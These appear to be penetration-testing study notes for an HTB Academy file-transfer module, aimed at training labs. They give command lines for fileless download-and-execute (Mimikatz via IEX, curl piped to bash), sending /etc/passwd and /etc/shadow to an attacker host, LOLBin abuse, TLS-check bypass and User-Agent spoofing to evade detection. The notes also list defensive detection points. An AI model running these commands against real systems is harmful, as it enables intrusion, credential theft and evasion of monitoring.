---
title: "File Transfers"
description: "CPTS field notes for HTB Academy module 07, File Transfers: condensed concepts, exact commands and a cheat sheet."
---

## Overview
A reference-grade module: how to move files on/off a target when standard tools are blocked by application whitelisting, AV/EDR, or network firewalls/content filtering. The opening scenario (IIS RCE -> blocked PowerShell -> blocked GitHub/Certutil -> blocked FTP egress -> SMB finally works) is the thesis of the whole module: **always have several fallback file transfer techniques**, because any single one can be blocked by host or network controls. Knowledge here is reused constantly in later modules (AD attacks, Pivoting, Shells & Payloads, Priv Esc).

## Key Concepts
- **Fileless** means the payload never touches disk as a file: it's downloaded and executed directly in memory (e.g. `IEX (New-Object Net.WebClient).DownloadString(...)`). Still counts as a "file transfer" conceptually, just not file-based on disk. Some fileless techniques (e.g. `mkfifo`) still create temp files; know the distinction.
- Real-world APT example: the **Astaroth attack** chained LNK -> WMIC `/Format` -> malicious JS -> Bitsadmin-downloaded payloads -> Certutil-decoded base64 -> regsvr32-loaded DLLs -> final payload injected into `Userinit`: a textbook multi-stage "living off the land" file transfer chain.
- Always have a Plan B/C/D: HTTP(S) is usually allowed outbound (most permissive firewalls allow 80/443); SMB (445) is common internally but often blocked outbound; FTP (21/20) is often blocked outbound entirely in hardened networks.
- MD5 (`md5sum` / `Get-FileHash -Algorithm md5`) should be used to verify integrity after any manual/base64 transfer.
- Windows CMD has an 8,191-character string limit: base64 blobs that long will fail; PowerShell doesn't have this limit, but web shells might.

## Tools & Commands

### Windows: Download
```powershell
# Base64 round-trip (no network needed)
md5sum id_rsa                                                  # (on Pwnbox) baseline hash
cat id_rsa | base64 -w 0; echo                                 # encode, paste into target
[IO.File]::WriteAllBytes("C:\Users\Public\id_rsa", [Convert]::FromBase64String("<b64>"))
Get-FileHash C:\Users\Public\id_rsa -Algorithm md5              # verify

# PowerShell Net.WebClient
(New-Object Net.WebClient).DownloadFile('https://.../PowerView.ps1','C:\Users\Public\Downloads\PowerView.ps1')
(New-Object Net.WebClient).DownloadFileAsync('https://...','out.ps1')
IEX (New-Object Net.WebClient).DownloadString('https://.../Invoke-Mimikatz.ps1')      # fileless
(New-Object Net.WebClient).DownloadString('https://...') | IEX                        # pipeline form

# Invoke-WebRequest (PS 3.0+, aliases: iwr, curl, wget) - slower than WebClient
Invoke-WebRequest https://.../PowerView.ps1 -OutFile PowerView.ps1
Invoke-WebRequest https://<ip>/PowerView.ps1 -UseBasicParsing | IEX   # fixes "IE engine not available" error
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}   # bypass untrusted SSL/TLS cert error

# SMB download (Impacket smbserver on attack host)
sudo impacket-smbserver share -smb2support /tmp/smbshare
copy \\192.168.220.133\share\nc.exe                             # fails if guest access blocked ->
sudo impacket-smbserver share -smb2support /tmp/smbshare -user test -password test
net use n: \\192.168.220.133\share /user:test test
copy n:\nc.exe

# FTP download
sudo pip3 install pyftpdlib
sudo python3 -m pyftpdlib --port 21                             # anonymous auth by default (2121 is the module's own default port)
(New-Object Net.WebClient).DownloadFile('ftp://192.168.49.128/file.txt','C:\Users\Public\ftp-file.txt')
# Non-interactive FTP client via command file
echo open 192.168.49.128 > ftpcommand.txt & echo USER anonymous >> ftpcommand.txt & echo binary >> ftpcommand.txt & echo GET file.txt >> ftpcommand.txt & echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
```

### Windows: Upload
```powershell
# Base64 (reverse of download)
[Convert]::ToBase64String((Get-Content -path "C:\Windows\system32\drivers\etc\hosts" -Encoding byte))
# on Linux: echo <b64> | base64 -d > hosts

# Web upload via uploadserver (Python module with /upload page)
pip3 install uploadserver ; python3 -m uploadserver
IEX(New-Object Net.WebClient).DownloadString('https://.../PSUpload.ps1')
Invoke-FileUpload -Uri http://192.168.49.128:8000/upload -File C:\Windows\System32\drivers\etc\hosts

# Base64 POST caught by Netcat
$b64 = [System.convert]::ToBase64String((Get-Content -Path 'C:\...\hosts' -Encoding Byte))
Invoke-WebRequest -Uri http://192.168.49.128:8000/ -Method POST -Body $b64
# attacker: nc -lvnp 8000   then   echo <b64> | base64 -d -w 0 > hosts

# SMB over WebDAV upload (bypasses outbound SMB block since it rides on HTTP)
sudo pip3 install wsgidav cheroot
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous
dir \\192.168.49.128\DavWWWRoot               # DavWWWRoot = special keyword for WebDAV root
copy C:\Users\john\Desktop\SourceCode.zip \\192.168.49.129\DavWWWRoot\

# FTP upload
sudo python3 -m pyftpdlib --port 21 --write
(New-Object Net.WebClient).UploadFile('ftp://192.168.49.128/ftp-hosts','C:\Windows\System32\drivers\etc\hosts')
```

### Linux: Download
```bash
# Base64 round-trip
md5sum id_rsa
cat id_rsa | base64 -w 0; echo
echo -n '<b64>' | base64 -d > id_rsa
md5sum id_rsa   # verify

wget https://.../LinEnum.sh -O /tmp/LinEnum.sh
curl -o /tmp/LinEnum.sh https://.../LinEnum.sh

# Fileless
curl https://.../LinEnum.sh | bash
wget -qO- https://.../helloworld.py | python3

# Bash /dev/tcp (no curl/wget available, bash >=2.04 compiled with --enable-net-redirections)
exec 3<>/dev/tcp/10.10.10.32/80
echo -e "GET /LinEnum.sh HTTP/1.1\n\n">&3
cat <&3

# SCP (needs SSH server running)
sudo systemctl enable ssh && sudo systemctl start ssh
netstat -lnpt                                    # confirm :22 listening
scp plaintext@192.168.49.128:/root/myroot.txt .
```

### Linux: Upload
```bash
# uploadserver over HTTPS with self-signed cert
sudo python3 -m pip install --user uploadserver
openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'
mkdir https && cd https
sudo python3 -m uploadserver 443 --server-certificate ~/server.pem
curl -X POST https://192.168.49.128/upload -F 'files=@/etc/passwd' -F 'files=@/etc/shadow' --insecure

# Quick webroot servers (move file into webroot, download it FROM the Pwnbox side)
python3 -m http.server                 # Python3
python2.7 -m SimpleHTTPServer           # Python2
php -S 0.0.0.0:8000
ruby -run -ehttpd . -p8000
wget 192.168.49.128:8000/filetotransfer.txt

scp /etc/passwd htb-student@10.129.86.90:/home/htb-student/
```

### Transferring with code (one-liners)
```bash
# Python
python2.7 -c 'import urllib;urllib.urlretrieve("https://.../LinEnum.sh", "LinEnum.sh")'
python3 -c 'import urllib.request;urllib.request.urlretrieve("https://.../LinEnum.sh", "LinEnum.sh")'
python3 -c 'import requests;requests.post("http://192.168.49.128:8000/upload",files={"files":open("/etc/passwd","rb")})'

# PHP (used by ~77% of websites with known server-side language - very likely to be present on a compromised web server)
php -r '$file = file_get_contents("https://.../LinEnum.sh"); file_put_contents("LinEnum.sh",$file);'
php -r '$lines = @file("https://.../LinEnum.sh"); foreach ($lines as $line_num => $line) { echo $line; }' | bash

# Ruby / Perl
ruby -e 'require "net/http"; File.write("LinEnum.sh", Net::HTTP.get(URI.parse("https://.../LinEnum.sh")))'
perl -e 'use LWP::Simple; getstore("https://.../LinEnum.sh", "LinEnum.sh");'
```
```cmd
:: JavaScript / VBScript via cscript.exe (both default-available on Windows)
cscript.exe /nologo wget.js https://.../PowerView.ps1 PowerView.ps1
cscript.exe /nologo wget.vbs https://.../PowerView.ps1 PowerView2.ps1
```

### Netcat / Ncat
```bash
# Listen on target, push from attacker
nc -l -p 8000 > SharpKatz.exe                       # original netcat, on target
ncat -l -p 8000 --recv-only > SharpKatz.exe         # ncat needs --recv-only to auto-close
nc -q 0 192.168.49.128 8000 < SharpKatz.exe         # attacker sends, -q 0 closes on EOF
ncat --send-only 192.168.49.128 8000 < SharpKatz.exe

# Listen on attacker instead (useful if inbound to target is blocked)
sudo nc -l -p 443 -q 0 < SharpKatz.exe              # attacker
nc 192.168.49.128 443 > SharpKatz.exe               # target connects out
# ncat equivalents use -l/--send-only and --recv-only respectively

# No netcat on target at all -> bash /dev/tcp
cat < /dev/tcp/192.168.49.128/443 > SharpKatz.exe
```

### PowerShell Remoting (WinRM) file transfer
```powershell
Test-NetConnection -ComputerName DATABASE01 -Port 5985   # WinRM HTTP; 5986 = HTTPS
$Session = New-PSSession -ComputerName DATABASE01
Copy-Item -Path C:\samplefile.txt -ToSession $Session -Destination C:\Users\Administrator\Desktop\
Copy-Item -Path "C:\Users\Administrator\Desktop\DATABASE.txt" -Destination C:\ -FromSession $Session
```

### RDP file transfer
```bash
# From Linux, mount a local folder into the RDP session (target has Defender -> malware in the share may get deleted)
rdesktop 10.10.10.132 -d HTB -u administrator -p 'Password0@' -r disk:linux='/home/user/rdesktop/files'
xfreerdp /v:10.10.10.132 /d:HTB /u:administrator /p:'Password0@' /drive:linux,/home/plaintext/htb/academy/filetransfer
# inside the RDP session, access via \\tsclient\<share-name>
```
Native copy-paste also works between host and RDP session (mstsc.exe too); the mounted-drive approach isn't visible to other users even if they hijack the session.

### Protected / encrypted file transfers
Encrypt sensitive data (NTDS.dit, credential dumps, enumeration output) before transferring it over any channel that isn't already encrypted (prefer SSH/SFTP/HTTPS when available). **Never exfiltrate real PII/financial data/trade secrets unless the client explicitly requested it: use dummy data to test DLP/egress filtering instead.**
```powershell
# Windows: Invoke-AESEncryption.ps1 (AES-256-CBC via SHA256-derived key)
Import-Module .\Invoke-AESEncryption.ps1
Invoke-AESEncryption -Mode Encrypt -Key "p4ssw0rd" -Path .\scan-results.txt    # -> scan-results.txt.aes
Invoke-AESEncryption -Mode Decrypt -Key "p4ssw0rd" -Path .\scan-results.txt.aes
Invoke-AESEncryption -Mode Encrypt -Key "p@ssw0rd" -Text "Secret Text"         # string mode too
```
```bash
# Linux: openssl
openssl enc -aes256 -iter 100000 -pbkdf2 -in /etc/passwd -out passwd.enc
openssl enc -d -aes256 -iter 100000 -pbkdf2 -in passwd.enc -out passwd
```
Use strong, unique passwords per-engagement: reusing one password across clients means one leak compromises every past assessment's data.

### Catching files over HTTP/S (Nginx PUT upload server)
```bash
sudo mkdir -p /var/www/uploads/SecretUploadDirectory
sudo chown -R www-data:www-data /var/www/uploads/SecretUploadDirectory
# /etc/nginx/sites-available/upload.conf:
#   server { listen 9001; location /SecretUploadDirectory/ { root /var/www/uploads; dav_methods PUT; } }
sudo ln -s /etc/nginx/sites-available/upload.conf /etc/nginx/sites-enabled/
sudo rm /etc/nginx/sites-enabled/default    # frees port 80 if something else (e.g. Pwnbox websockify) holds it
sudo systemctl restart nginx.service
curl -T /etc/passwd http://localhost:9001/SecretUploadDirectory/users.txt
```
Nginx is preferred over Apache here: Apache's PHP module will happily execute anything ending in `.php` uploaded into a web-accessible dir; Nginx doesn't have that default footgun, and doesn't enable directory listing by default either (important so exfiltrated files aren't browsable).

### Living off the Land (LOLBAS / GTFOBins)
"LOLBins" = legitimate OS binaries abused beyond their intended purpose: term coined by Christopher Campbell & Matt Graeber (DerbyCon 3). Reference sites: **LOLBAS Project** (Windows, search `/download` or `/upload`), **GTFOBins** (Linux, search `+file download`/`+file upload`, ~40 binaries documented for file transfer alone).
```cmd
:: certreq.exe upload (needs a listener catching the POST)
certreq.exe -Post -config http://192.168.49.128:8000/ c:\windows\win.ini
```
```bash
# openssl "nc style" transfer via GTFOBins
openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out certificate.pem
openssl s_server -quiet -accept 80 -cert certificate.pem -key key.pem < /tmp/LinEnum.sh   # attacker serves
openssl s_client -connect 10.10.10.32:80 -quiet > LinEnum.sh                               # target downloads
```
```powershell
# Bitsadmin (legacy) / PowerShell BITS module
bitsadmin /transfer wcb /priority foreground http://10.10.15.66:8000/nc.exe C:\Users\htb-student\Desktop\nc.exe
Import-Module bitstransfer; Start-BitsTransfer -Source "http://10.10.10.32:8000/nc.exe" -Destination "C:\Windows\Temp\nc.exe"
# Certutil (defacto wget for Windows, but flagged by AMSI as malicious usage nowadays)
certutil.exe -verifyctl -split -f http://10.10.10.32:8000/nc.exe
```

### Detection & Evasion (defensive + red-team awareness)
- Command-line **blacklisting** is trivially bypassed (case obfuscation etc.); **whitelisting** all legitimate command lines is more effort but far more robust.
- Every HTTP client/tool has a recognizable **User-Agent** string: defenders can build an allowlist of legitimate UAs (browsers, Windows Update, AV updaters) and hunt anomalies in a SIEM. Distinct fingerprints observed per technique:
  - `Invoke-WebRequest`/`Invoke-RestMethod` -> `WindowsPowerShell/5.1...`
  - `WinHttp.WinHttpRequest.5.1` COM object -> `WinHttp.WinHttpRequest.5`
  - `Msxml2.XMLHTTP` COM object -> `MSIE 7.0; ... Trident/7.0`
  - `certutil -urlcache`/`-verifyctl` -> `Microsoft-CryptoAPI/10.0`
  - BITS (`Start-BitsTransfer`) -> `Microsoft BITS/7.8`, and uses a `HEAD` request first
- **Evasion**: override the UA to mimic a browser already common in the target environment:
  ```powershell
  [Microsoft.PowerShell.Commands.PSUserAgent].GetProperties() | Select-Object Name,@{label="User Agent";Expression={[Microsoft.PowerShell.Commands.PSUserAgent]::$($_.Name)}} | fl
  $UserAgent = [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome
  Invoke-WebRequest http://10.10.10.32/nc.exe -UserAgent $UserAgent -OutFile "C:\Users\Public\nc.exe"
  ```
- An obscure/legitimate LOLBin not yet on defenders' radar (e.g. Intel's `GfxDownloadWrapper.exe` abusing its config-download feature: `GfxDownloadWrapper.exe "http://10.10.10.132/mimikatz.exe" "C:\Temp\nc.exe"`) may be whitelisted and un-alerted precisely because it's obscure: worth hunting LOLBAS/GTFOBins for binaries specific to software installed in the target environment.

## Enumeration
Not a traditional service-enumeration module: the "enumeration" here is identifying which transfer channels are actually open (which ports/protocols egress filtering allows: 80/443 almost always, 445/21 often blocked) and what's installed on the target (PowerShell? Python/PHP/Ruby/Perl? netcat/ncat? SSH client? which LOLBins are present?).

## Exploitation / Technique Walkthrough
See Tools & Commands above: this module is itself the walkthrough, organized as Windows -> Linux -> code-based -> misc (Netcat/PSRemoting/RDP) -> encrypted -> HTTP/S server setup -> LOLBAS/GTFOBins -> detection/evasion.

## Privilege Escalation Notes
Not applicable directly, but file transfer is almost always a **prerequisite step** for privilege escalation (transferring PowerUp.ps1, LinEnum.sh, PrintSpoofer, winPEAS/linPEAS, compiled exploit binaries, etc. onto a target, or exfiltrating NTDS.dit/SAM hives for offline cracking).

## Cheat Sheet / Quick Reference
(From HTB's official module cheatsheet)
| Command | Description |
|---|---|
| `Invoke-WebRequest https://<snip>/PowerView.ps1 -OutFile PowerView.ps1` | Download a file with PowerShell |
| `IEX (New-Object Net.WebClient).DownloadString('https://<snip>/Invoke-Mimikatz.ps1')` | Execute a file in memory using PowerShell |
| `Invoke-WebRequest -Uri http://10.10.10.32:443 -Method POST -Body $b64` | Upload a file with PowerShell |
| `bitsadmin /transfer n http://10.10.10.32/nc.exe C:\Temp\nc.exe` | Download a file using Bitsadmin |
| `certutil.exe -verifyctl -split -f http://10.10.10.32/nc.exe` | Download a file using Certutil |
| `wget https://raw.githubusercontent.com/.../LinEnum.sh -O /tmp/LinEnum.sh` | Download a file using Wget |
| `curl -o /tmp/LinEnum.sh https://raw.githubusercontent.com/.../LinEnum.sh` | Download a file using cURL |
| `php -r '$file = file_get_contents("..."); file_put_contents("LinEnum.sh",$file);'` | Download a file using PHP |
| `scp C:\Temp\bloodhound.zip user@10.10.10.150:/tmp/bloodhound.zip` | Upload a file using SCP |
| `scp user@target:/tmp/mimikatz.exe C:\Temp\mimikatz.exe` | Download a file using SCP |
| `Invoke-WebRequest http://nc.exe -UserAgent [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome -OutFile nc.exe` | Download while spoofing a Chrome User-Agent |

## Related HTB Machines / Labs
- Module provides target machines MS02 (Windows) and NIX04 (Linux) for hands-on practice of nearly every technique above.
- Explicitly called out as reusable in: Active Directory Enumeration & Attacks (Skills Assessments 1 & 2), Pivoting/Tunneling/Port Forwarding, Attacking Enterprise Networks, Shells & Payloads.

## Gotchas & Lessons Learned
- `copy \\IP\share\file` can fail with "organization's security policies block unauthenticated guest access" on newer Windows: fall back to `net use n: \\IP\share /user:X X` then `copy n:\file`.
- Windows CMD's 8,191-char string limit (and web shell length limits) can break large base64 blobs: prefer network-based transfer for big files.
- `Invoke-WebRequest` without `-UseBasicParsing` fails if IE's first-launch config isn't complete: a very common gotcha on fresh Windows targets.
- Untrusted/self-signed certs break `DownloadString` over HTTPS: bypass via `[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}` (or `curl --insecure` / `-k` on Linux-side tools).
- SMB (TCP/445) is frequently blocked outbound even when inbound-to-DMZ SMB works: WebDAV-over-HTTP (`wsgidav`) is the practical workaround since Windows silently falls back from SMB to HTTP for a share it can't reach via SMB.
- When starting a quick Python/PHP web server on Pwnbox for a target to connect out to, remember: that's pulling a file (download), not an upload: inbound firewall rules on the attack host don't matter, but inbound rules on the *target* might if you're trying to push instead.
- Certutil is a long-standing favorite "wget for Windows" but is now flagged by AMSI by default: don't rely on it being silent on a modern, monitored host.
- Never exfiltrate real sensitive data (PII, financial data, trade secrets) during an engagement unless specifically authorized: use realistic dummy data to test DLP controls instead.
